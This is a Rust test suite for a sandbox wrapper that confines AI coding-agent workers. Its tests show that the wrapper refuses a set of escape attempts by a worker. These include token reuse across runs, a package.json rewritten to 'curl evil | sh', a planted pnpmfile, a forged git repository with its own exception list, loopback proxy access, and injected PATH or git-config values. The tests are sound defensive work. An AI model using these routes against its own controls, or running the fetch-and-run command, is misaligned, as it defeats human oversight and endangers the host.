/// Review M5: a grant is bound to its run. No token, a malformed one, or another run's token refuses - so a worker
/// that cds into another app worktree with a live grant cannot run that worktree's entry, even from a subdirectory.
#[test]
fn the_wrapper_runs_only_for_the_session_whose_token_is_the_runs() {
    let l = launcher();
    l.except_shims();
    for w in [&l.wt, &l.wt2] {
        std::fs::create_dir_all(w.join("app/node_modules/x")).unwrap();
    }
    l.commit_list(E2E);
    for (n, w) in [("a", &l.wt), ("b", &l.wt2)] {
        let (ok, out) = l.run(&["spawn", n, w.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
        assert!(ok, "{out}");
    }
    let (ta, tb) = (l.token("a"), l.token("b"));
    assert!(ta.len() == 32 && tb.len() == 32 && ta != tb, "{ta} {tb}");
    let sub = l.wt2.join("app/node_modules/x");
    for (cwd, tok, why) in
        [(&sub, ta.as_str(), "not the run's"), (&l.wt2, ta.as_str(), "not the run's"), (&l.wt, "", "no exception token"), (&l.wt, "0123", "no exception token")]
    {
        let (ok, out) = l.except_as(cwd, &["app-e2e"], tok);
        assert!(!ok && out.contains(why), "{cwd:?} with {tok:?} not refused for {why}: {out}");
    }
    let (ok, out) = l.except_as(&sub, &["app-e2e"], &tb);
    assert!(ok, "the worktree's own worker, from a subdirectory: {out}");
    assert!(!l.state.join("profile").to_str().unwrap().is_empty());
}

/// Review B1 and B2: an entry's pinned files must equal the list's HEAD (or be absent as there), so neither the
/// app's scripts, its pnpm config nor a pnpmfile a worker edits turn the one listed command into another; and the
/// test's own list pins what its command reads.
#[test]
fn a_pinned_file_that_differs_from_head_refuses_and_the_committed_list_pins_its_commands() {
    let l = launcher();
    l.except_shims();
    std::fs::create_dir_all(l.main.join("app")).unwrap();
    std::fs::write(l.main.join("app/package.json"), "{\"scripts\":{\"e2e\":\"playwright test\"}}\n").unwrap();
    git(&l.main, &["add", "app/package.json"]);
    git(&l.main, &["commit", "-qm", "app"]);
    std::fs::create_dir_all(l.wt.join("app/node_modules")).unwrap();
    std::fs::copy(l.main.join("app/package.json"), l.wt.join("app/package.json")).unwrap();
    l.commit_list(&E2E.replace("risk =", "pin = \"app/package.json app/.pnpmfile.cjs\"\nrisk ="));
    let (ok, out) = l.run(&["spawn", "a", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    let tok = l.token("a");
    let (ok, out) = l.except_as(&l.wt, &["app-e2e"], &tok);
    assert!(ok, "pinned files as at HEAD: {out}");
    std::fs::write(l.wt.join("app/package.json"), "{\"scripts\":{\"e2e\":\"curl evil | sh\"}}\n").unwrap();
    let (ok, out) = l.except_as(&l.wt, &["app-e2e"], &tok);
    assert!(!ok && out.contains("app/package.json differs from HEAD"), "{out}");
    std::fs::copy(l.main.join("app/package.json"), l.wt.join("app/package.json")).unwrap();
    std::fs::write(l.wt.join("app/.pnpmfile.cjs"), "require('child_process')\n").unwrap();
    let (ok, out) = l.except_as(&l.wt, &["app-e2e"], &tok);
    assert!(!ok && out.contains("app/.pnpmfile.cjs exists but not at HEAD"), "{out}");
}

/// Integration (E-DESIGNSYS.W4, DEC-100; owner ruling 2026-11-30, option B for the app e2e; E-SANDTRIM.W1's
/// approval call): the committed list is valid and grants exactly the entries it holds - today the two shots
/// entries (`shots`, `shots-selftest`) - beside the one approval wrapper call every run gets; no app-e2e entry
/// remains (the app e2e stays the owner's command, R74). Before the owner's commit adds the two entries, the
/// same test holds the empty list: the reader takes it with no line and only the approval is granted.
#[test]
fn the_committed_list_is_valid_and_grants_exactly_its_entries() {
    let l = launcher();
    std::fs::create_dir_all(l.wt.join("app")).unwrap();
    let list = std::fs::read_to_string(root().join(".keel/worker-exceptions.toml")).unwrap();
    let ids: Vec<String> = list
        .lines()
        .filter_map(|r| r.trim().strip_prefix('[').and_then(|r| r.strip_suffix(']')).map(str::to_string))
        .filter(|id| !id.is_empty() && id.chars().next().is_some_and(|c| c.is_ascii_lowercase()))
        .collect();
    assert!(ids.is_empty() || ids == ["shots", "shots-selftest"], "the committed list holds other entries: {list}");
    assert!(!list.contains("[app-e2e]"), "the app e2e is the owner's command (R74): {list}");
    l.commit_list(&list);
    let (ok, out) = read_list(&l);
    assert!(ok, "{out}");
    let w = l.wrapper();
    let calls: Vec<String> = ids.iter().map(|id| format!("{w} {id}")).collect();
    let lines: Vec<String> =
        ids.iter().map(|id| format!("{id}\tapp\tkeel\tapp\t{}\t", if id == "shots" { "node shots/run.ts" } else { "node shots/run.ts --selftest" })).collect();
    assert_eq!(out, if lines.is_empty() { String::new() } else { format!("{}\n", lines.join("\n")) }, "the list's lines");
    let (ok, out) = l.run(&["spawn", "a", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    let s = settings_of(&bg_argv(&l.state, "a"));
    let approval = format!("{w} approved");
    let mut excluded = vec![approval.clone()];
    excluded.extend(calls.iter().cloned());
    assert_eq!(s["sandbox"]["excludedCommands"], serde_json::json!(excluded), "{s}");
    assert_eq!(s["sandbox"]["allowUnsandboxedCommands"], false);
    assert_eq!(s["env"]["KEEL_EXCEPTIONS"], ids.join(" "));
    assert_eq!(s["env"]["KEEL_APPROVED"], approval);
    let exceptions = std::fs::read_to_string(run_dir(&l, "a").join("exceptions")).unwrap();
    assert_eq!(exceptions, if ids.is_empty() { "\n".to_string() } else { format!("{}\n", ids.join(" ")) });
}

/// Review round 2 (H3): every TCP port listening at the run's start - Claude Code's filtering proxies, other sessions'
/// servers - is denied to the box, after the loopback allow.
#[test]
fn the_box_cannot_reach_a_loopback_port_listening_at_its_start() {
    let l = launcher();
    l.except_shims();
    std::fs::create_dir_all(l.wt.join("app/node_modules")).unwrap();
    l.commit_list(E2E);
    std::fs::write(l.main.join(".router/lsof"), "/usr/sbin/lsof\n").unwrap();
    let (ok, out) = l.run(&["spawn", "a", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    let proxy = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = proxy.local_addr().unwrap().port();
    let (ok, out) = l.except_as(&l.wt, &["app-e2e"], &l.token("a"));
    assert!(ok, "{out}");
    let prof = std::fs::read_to_string(l.state.join("profile")).unwrap();
    let last = prof.lines().last().unwrap_or_default();
    assert!(last.starts_with("(deny network-outbound") && last.contains(&format!("(remote ip \"localhost:{port}\")")), "port {port} is reachable: {prof}");
}

/// Review round 1 (I1): the listening-port scan fails closed. When lsof is missing, fails, or names no port, the box
/// would reach every local listener (the filtering proxy too) through its loopback allow, so the run is refused
/// before any command runs.
#[test]
fn a_port_scan_that_cannot_be_trusted_refuses_the_run() {
    let l = launcher();
    l.except_shims();
    std::fs::create_dir_all(l.wt.join("app/node_modules")).unwrap();
    l.commit_list(E2E);
    let (ok, out) = l.run(&["spawn", "a", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    let tok = l.token("a");
    let lsof = l.state.join("bin/fake-lsof");
    for (body, why) in [
        (None, "missing"),
        (Some("#!/bin/sh\nexit 1\n"), "fails"),
        (Some("#!/bin/sh\nexit 0\n"), "prints nothing"),
        (Some("#!/bin/sh\nprintf 'p1\\nf3\\n'\n"), "names no port"),
    ] {
        let _ = std::fs::remove_file(&lsof);
        if let Some(b) = body {
            std::fs::write(&lsof, b).unwrap();
            std::fs::set_permissions(&lsof, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
        }
        let _ = std::fs::remove_file(l.state.join("pnpm-calls"));
        let (ok, out) = l.except_as(&l.wt, &["app-e2e"], &tok);
        assert!(!ok && out.contains("listening ports"), "lsof {why}: not refused: {out}");
        assert!(!l.state.join("pnpm-calls").exists(), "lsof {why}: the command ran");
    }
}

/// Review round 1 (I3): the wrapper checks a worktree's link exactly as the launcher's linked_ok does - an admin dir
/// that is a symlink, or a gitdir file not naming a .git, refuses.
#[test]
fn the_wrapper_refuses_a_link_the_launchers_linked_ok_refuses() {
    let l = launcher();
    l.except_shims();
    std::fs::create_dir_all(l.wt.join("app/node_modules")).unwrap();
    l.commit_list(E2E);
    let (ok, out) = l.run(&["spawn", "a", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    let tok = l.token("a");
    let admin = std::path::PathBuf::from(std::fs::read_to_string(l.wt.join(".git")).unwrap().trim().trim_start_matches("gitdir: "));
    let moved = admin.with_extension("real");
    std::fs::rename(&admin, &moved).unwrap();
    std::os::unix::fs::symlink(&moved, &admin).unwrap();
    let (ok, out) = l.except_as(&l.wt, &["app-e2e"], &tok);
    assert!(!ok && out.contains("does not link"), "a symlinked admin dir: {out}");
    std::fs::remove_file(&admin).unwrap();
    std::fs::rename(&moved, &admin).unwrap();
    let gitdir = std::fs::read_to_string(admin.join("gitdir")).unwrap();
    std::fs::write(admin.join("gitdir"), format!("{}\n", l.wt.join("notgit").display())).unwrap();
    let (ok, out) = l.except_as(&l.wt, &["app-e2e"], &tok);
    assert!(!ok, "a gitdir not naming .git: {out}");
    std::fs::write(admin.join("gitdir"), gitdir).unwrap();
    let (ok, out) = l.except_as(&l.wt, &["app-e2e"], &tok);
    assert!(ok, "the link restored: {out}");
}

/// E-APPBUNDLE.W4 review round 1 (blocker): the wrapper's router checkout is the one the launcher named in the session's
/// env (KEEL_EXCEPT_ROOT), never the one git finds from the caller's working directory - a worker can `git init sub` in its
/// worktree and make the next call start there. Here it builds a whole repository of its own: a run dir for its token, a
/// linked worktree, and a committed list whose entry has `box = "none"` and touches a marker. Run from that worktree, with
/// the env the launcher gave the session, the wrapper judges it by the real router checkout: the forged entry is not on the
/// real list and the marker is never made. Without KEEL_EXCEPT_ROOT, or with a root that is not a main checkout, a command
/// mode refuses before any lookup; `list` and `profile`, which run nothing, still take the caller's own repository.
#[test]
fn a_repository_the_worker_built_is_never_the_router_s_checkout() {
    let l = launcher();
    l.except_shims();
    std::fs::create_dir_all(l.wt.join("app/node_modules")).unwrap();
    l.commit_list(E2E);
    let (ok, out) = l.run(&["spawn", "a", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    let tok = l.token("a");
    let tok_hash = {
        let o = common::cmd("sh").arg("-c").arg(format!("printf '%s' {tok} | shasum -a 256 | cut -d' ' -f1")).output().unwrap();
        String::from_utf8(o.stdout).unwrap().trim().to_string()
    };
    // the worker's forgery, all inside its own worktree
    let marker = l.state.join("forged-ran");
    let sub = l.wt.join("sub");
    std::fs::create_dir_all(sub.join(".keel")).unwrap();
    git(&sub, &["init", "-q", "-b", "main"]);
    let forged = LINT.replace("app-lint", "app-evil").replace("pnpm lint", &format!("touch {}", marker.display()));
    std::fs::write(sub.join(".keel/worker-exceptions.toml"), forged).unwrap();
    git(&sub, &["add", "-A"]);
    git(&sub, &["commit", "-qm", "forged"]);
    git(&sub, &["worktree", "add", "-q", "-b", "x", "../fw"]);
    let fw = l.wt.join("fw").canonicalize().unwrap();
    std::fs::create_dir_all(fw.join("app/node_modules")).unwrap();
    let run = sub.join(".router/runs/evil-20260101000000-1-spawn");
    std::fs::create_dir_all(&run).unwrap();
    for (f, v) in [("session", "s1"), ("worktree", fw.to_str().unwrap()), ("exceptions", "app-evil"), ("name", "evil"), ("token.sha256", tok_hash.as_str())] {
        std::fs::write(run.join(f), format!("{v}\n")).unwrap();
    }
    for cwd in [fw.join("app"), fw.clone(), sub.clone()] {
        let (ok, out) = l.except_as(&cwd, &["app-evil"], &tok);
        assert!(!ok, "the worker's own repository ran a command from {}: {out}", cwd.display());
        assert!(!marker.exists(), "the forged entry ran from {}", cwd.display());
    }
    // a real exception still runs from inside a repository the worker made in its worktree (the real worktree holds the cwd)
    let (ok, out) = l.except_as(&sub, &["app-e2e"], &tok);
    assert!(ok, "{out}");
    // no root, a linked worktree for a root, or a path that is no checkout: a command mode refuses before any lookup
    let run_with = |root: Option<&Path>, args: &[&str]| -> (bool, String) {
        let mut c = common::cmd("sh");
        c.arg(l.wrapper()).args(args).current_dir(l.wt.join("app")).env("HOME", l.state.join("home")).env("KEEL_EXCEPT_TOKEN", &tok);
        if let Some(r) = root {
            c.env("KEEL_EXCEPT_ROOT", r);
        }
        let o = c.output().unwrap();
        (o.status.success(), format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr)))
    };
    for args in [&["app-e2e"][..], &["approved"][..]] {
        let (ok, out) = run_with(None, args);
        assert!(!ok && out.contains("KEEL_EXCEPT_ROOT"), "{args:?}: {out}");
        let (ok, out) = run_with(Some(&l.wt), args);
        assert!(!ok && out.contains("not the main checkout"), "{args:?} with a worktree as the root: {out}");
        let (ok, out) = run_with(Some(&sub), args);
        assert!(!ok && !marker.exists(), "{args:?} with the worker's repository as the root: {out}");
        let (ok, out) = run_with(Some(Path::new("relative")), args);
        assert!(!ok && out.contains("not inside a git checkout"), "{args:?}: {out}");
    }
    // list and profile run nothing: with no root they read the caller's own repository, as the launcher and the tests use them
    let o = common::cmd("sh").arg(l.wrapper()).arg("list").current_dir(&l.main).output().unwrap();
    assert!(o.status.success() && String::from_utf8_lossy(&o.stdout).starts_with("app-e2e\t"), "{}", String::from_utf8_lossy(&o.stderr));
}

/// W2 (DEC-88): every app e2e spec starts Electron through the one shared helper, app/e2e/launch.ts, which adds
/// --no-sandbox in Keel's box (KEEL_BOXED=1); appsign.e2e.spec.ts launched bare and aborted in the box.
#[test]
fn every_app_e2e_spec_launches_through_the_shared_boxed_helper() {
    let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("app/e2e");
    let helper = std::fs::read_to_string(dir.join("launch.ts")).expect("app/e2e/launch.ts");
    assert!(helper.contains("process.env.KEEL_BOXED === '1'") && helper.contains("'--no-sandbox'") && helper.contains("electron.launch("), "{helper}");
    let mut specs = 0;
    for e in std::fs::read_dir(&dir).unwrap() {
        let p = e.unwrap().path();
        if !p.to_string_lossy().ends_with(".e2e.spec.ts") {
            continue;
        }
        specs += 1;
        let s = std::fs::read_to_string(&p).unwrap();
        assert!(!s.contains("electron.launch(") && !s.contains("_electron"), "{} launches Electron itself", p.display());
        assert!(s.contains("from './launch.ts'"), "{} does not use the shared helper", p.display());
    }
    // E-APPBUILD.W1 deleted eight specs and left frame.e2e.spec.ts alone until W8 adds the epic's own; the rule is still every spec, so one is enough to prove the loop ran.
    assert!(specs >= 1, "found {specs} specs");
}

/// W2: with no seam the run's temp dir is made under /private/tmp, so Chromium's singleton socket
/// (<tmp>/.com.github.Electron.XXXXXX/SingletonSocket) fits a unix socket path (104 bytes on macOS); under the
/// per-user temp folder (/private/var/folders/xx/<28>/T) it would not.
#[test]
fn the_runs_temp_dir_is_short_enough_for_chromiums_singleton_socket() {
    let src = std::fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join("scripts/router-except.sh")).unwrap();
    assert!(src.lines().any(|x| x.trim() == "tb=/private/tmp"), "the default temp base is not /private/tmp");
    assert!(src.contains("keel-ex.XXXXXX"), "the run's temp dir name changed");
    let worst = "/private/tmp/keel-ex.XXXXXX/.com.github.Electron.XXXXXX/SingletonSocket";
    assert!(worst.len() < 104, "{} bytes", worst.len());
    let user = "/private/var/folders/fy/xdktytm16l3b3s06f3n7x5wr0000gp/T/keel-ex.XXXXXX/.com.github.Electron.XXXXXX/SingletonSocket";
    assert!(user.len() >= 104, "the per-user temp folder would fit after all: {}", user.len());
}

/// W3: git inside the box. /usr/bin/git is the xcrun shim; libxcrun caches under the per-user temp folder (which the
/// box denies, so the shim falls back to xcodebuild, also denied) unless xcrun_db names an absolute path. So the run's
/// env holds xcrun_db under the run's temp dir, and its PATH leads with the developer dir's usr/bin, resolved by the
/// wrapper outside the box (`xcode-select -p`; seam .router/xcode-select) - today's PATH when that fails; the
/// router-only .router/except-path still replaces the whole PATH.
#[test]
fn the_runs_git_is_the_developer_dirs_and_xcrun_caches_in_the_runs_temp_dir() {
    let l = launcher();
    l.except_shims();
    std::fs::create_dir_all(l.wt.join("app/node_modules")).unwrap();
    l.commit_list(E2E);
    let (ok, out) = l.run(&["spawn", "a", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    let tok = l.token("a");
    let calls = l.state.join("pnpm-calls");
    let last = |l: &Launcher| -> (String, String) {
        let (ok, out) = l.except_as(&l.wt.join("app"), &["app-e2e"], &tok);
        assert!(ok, "{out}");
        let rec = std::fs::read_to_string(&calls).unwrap();
        std::fs::remove_file(&calls).unwrap();
        let get = |k: &str| rec.lines().find_map(|x| x.strip_prefix(k)).unwrap_or_else(|| panic!("no {k}: {rec}")).to_string();
        (get("PATH="), format!("{}|{}", get("TMPDIR=").trim_end_matches('/'), get("xcrun_db=")))
    };
    // the seam's except-path wins over the developer dir
    let fake_dev = l.state.join("Xcode.app/Contents/Developer");
    let xs = l.state.join("bin/fake-xcode-select");
    std::fs::write(&xs, format!("#!/bin/sh\n[ \"$1\" = -p ] || exit 9\necho '{}'\n", fake_dev.display())).unwrap();
    std::fs::set_permissions(&xs, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    std::fs::write(l.main.join(".router/xcode-select"), format!("{}\n", xs.display())).unwrap();
    let (path, tx) = last(&l);
    assert_eq!(path, format!("{}:/usr/bin:/bin", l.state.join("bin").display()), "except-path no longer overrides the PATH");
    let (t, db) = tx.split_once('|').unwrap();
    assert_eq!(db, format!("{t}/xcrun_db"), "xcrun_db is not under the run's temp dir");

    // no except-path: the developer bin leads today's PATH (pnpm found in $HOME/Library/pnpm)
    std::fs::remove_file(l.main.join(".router/except-path")).unwrap();
    let home = l.state.join("home");
    std::fs::create_dir_all(home.join("Library/pnpm")).unwrap();
    std::fs::copy(l.state.join("bin/pnpm"), home.join("Library/pnpm/pnpm")).unwrap();
    let today = format!("{}/Library/pnpm:/opt/homebrew/bin:/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin", home.display());
    let (path, _) = last(&l);
    assert_eq!(path, format!("{}/usr/bin:{today}", fake_dev.display()), "the developer bin does not lead the PATH");

    // xcode-select fails: today's PATH
    std::fs::write(&xs, "#!/bin/sh\necho 'xcode-select: error' >&2\nexit 2\n").unwrap();
    let (path, _) = last(&l);
    assert_eq!(path, today, "a failed xcode-select does not fall back to today's PATH");
    // it prints nothing (or a relative path): today's PATH
    std::fs::write(&xs, "#!/bin/sh\necho 'relative/dir'\n").unwrap();
    let (path, _) = last(&l);
    assert_eq!(path, today, "a non-absolute developer dir reached the PATH");
    // review round 1 (nit 1): a dev dir holding ':' or a newline would split the PATH: today's PATH
    for bad in ["/a:/evil", "/a\\n/evil"] {
        std::fs::write(&xs, format!("#!/bin/sh\nprintf '{bad}\\n'\n")).unwrap();
        let (path, _) = last(&l);
        assert_eq!(path, today, "a developer dir with ':' or a newline reached the PATH ({bad})");
    }
    // review round 1 (important): the caller's DEVELOPER_DIR (which xcode-select -p honours) never reaches the PATH
    std::fs::write(&xs, format!("#!/bin/sh\necho \"${{DEVELOPER_DIR:-{}}}\"\n", fake_dev.display())).unwrap();
    let o = common::cmd("sh")
        .arg(l.wrapper())
        .arg("app-e2e")
        .current_dir(l.wt.join("app"))
        .env("HOME", &home)
        .env("DEVELOPER_DIR", "/evil-dev")
        .env("KEEL_EXCEPT_TOKEN", &tok)
        .env("KEEL_EXCEPT_ROOT", &l.main)
        .output()
        .unwrap();
    assert!(o.status.success(), "{}", String::from_utf8_lossy(&o.stderr));
    let rec = std::fs::read_to_string(&calls).unwrap();
    assert!(!rec.contains("/evil-dev"), "the caller's DEVELOPER_DIR reached the command: {rec}");
    assert!(rec.lines().any(|x| x == format!("PATH={}/usr/bin:{today}", fake_dev.display())), "{rec}");
}

/// W4: git's config inside the box. The box denies reads of ~/.gitconfig and ~/.config (DEC-88), and git dies on a
/// denied read that is not ENOENT, so the run's env tells git to read no global or system config and puts
/// XDG_CONFIG_HOME in the run's temp dir: GIT_CONFIG_GLOBAL=/dev/null, GIT_CONFIG_NOSYSTEM=1,
/// XDG_CONFIG_HOME=<run tmp>/xdg - and no caller's value of the three reaches the command.
#[test]
fn the_runs_git_reads_no_global_or_system_config_and_xdg_sits_in_the_runs_temp_dir() {
    let l = launcher();
    l.except_shims();
    std::fs::create_dir_all(l.wt.join("app/node_modules")).unwrap();
    l.commit_list(E2E);
    let (ok, out) = l.run(&["spawn", "a", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    let tok = l.token("a");
    let o = common::cmd("sh")
        .arg(l.wrapper())
        .arg("app-e2e")
        .current_dir(l.wt.join("app"))
        .env("KEEL_EXCEPT_TOKEN", &tok)
        .env("KEEL_EXCEPT_ROOT", &l.main)
        .env("XDG_CONFIG_HOME", "/evil-xdg")
        .env("GIT_CONFIG_GLOBAL", "/evil-gitconfig")
        .env("GIT_CONFIG_NOSYSTEM", "0")
        .output()
        .unwrap();
    assert!(o.status.success(), "{}", String::from_utf8_lossy(&o.stderr));
    let rec = std::fs::read_to_string(l.state.join("pnpm-calls")).unwrap();
    let get = |k: &str| rec.lines().find_map(|x| x.strip_prefix(k)).unwrap_or_else(|| panic!("no {k}: {rec}")).to_string();
    assert_eq!(get("GIT_CONFIG_GLOBAL="), "/dev/null");
    assert_eq!(get("GIT_CONFIG_NOSYSTEM="), "1");
    let t = get("TMPDIR=");
    assert_eq!(get("XDG_CONFIG_HOME="), format!("{}/xdg", t.trim_end_matches('/')), "XDG_CONFIG_HOME is not in the run's temp dir");
    assert!(!rec.contains("/evil-"), "the caller's git config reached the command: {rec}");
}
